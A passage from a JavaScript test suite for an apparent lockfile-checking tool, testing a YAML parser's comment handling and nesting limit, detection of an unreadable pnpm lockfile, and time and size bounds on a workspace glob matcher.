  assert.deepEqual(y.parseYaml('a: v # c\nb: w\n'), { a: 'v', b: 'w' })
  assert.deepEqual(y.parseYaml('a: v#c\n  more\n'), { a: 'v#c more' })
  const deep = n => Array.from({ length: n }, (_, k) => ' '.repeat(k) + 'a:').join('\n') + '\n'
  assert.doesNotThrow(() => y.parseYaml(deep(60)))
  assert.throws(() => y.parseYaml(deep(70)), /nested more than 64/)
  const hidden = await pnpmDiff(pnpmLock(), pnpmLock({ packages: ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`, '    deprecated: old # note', '      hidden words'] }))
  assert.equal(hidden.code, 3, hidden.stdout)
  assert.equal(hidden.report.findings[0].code, 'lockfile-unreadable')
})

test('the workspace matcher refuses patterns and folders past its bounds, quickly', { timeout: 30_000 }, async () => {
  const timed = (what, f) => { const t = Date.now(); f(); const ms = Date.now() - t; assert.ok(ms < 1000, `${what}: ${ms} ms`) }
  const deep = Array(50_000).fill('a').join('/')
  timed('segments', () => assert.equal(lockfiles.workspaceMatcher([Array(50_000).fill('*').join('/')])(deep), false))
  timed('globstars', () => assert.equal(lockfiles.workspaceMatcher(['**/'.repeat(50_000) + 'zz'])(deep + '/zz'), false))
  timed('long pattern', () => assert.equal(lockfiles.workspaceMatcher(['x'.repeat(2_000_000) + '{a,b}'.repeat(10)])('x'), false))
  // one list expands to 1024 patterns in all: the first pattern takes them, the 1999 others are not read
  timed('many patterns', () => assert.equal(lockfiles.workspaceMatcher(Array(2000).fill('p/' + '{a,b}'.repeat(10)))('p/' + 'b'.repeat(10)), true))
  assert.equal(lockfiles.workspaceMatcher(['p/' + '{a,b}'.repeat(10), 'q/*'])('q/x'), false)
  // within the bounds, as before; past them, a folder is no workspace and an exclusion excludes every one
  assert.equal(lockfiles.workspaceMatcher(['**'])(Array(64).fill('a').join('/')), true)
  assert.equal(lockfiles.workspaceMatcher(['**'])(Array(65).fill('a').join('/')), false)
  assert.equal(lockfiles.workspaceMatcher(['packages/*'])('packages/' + 'a'.repeat(600)), false)
  assert.equal(lockfiles.workspaceMatcher(['packages/*', '!' + 'x/'.repeat(200) + 'y'])('packages/a'), false)
})
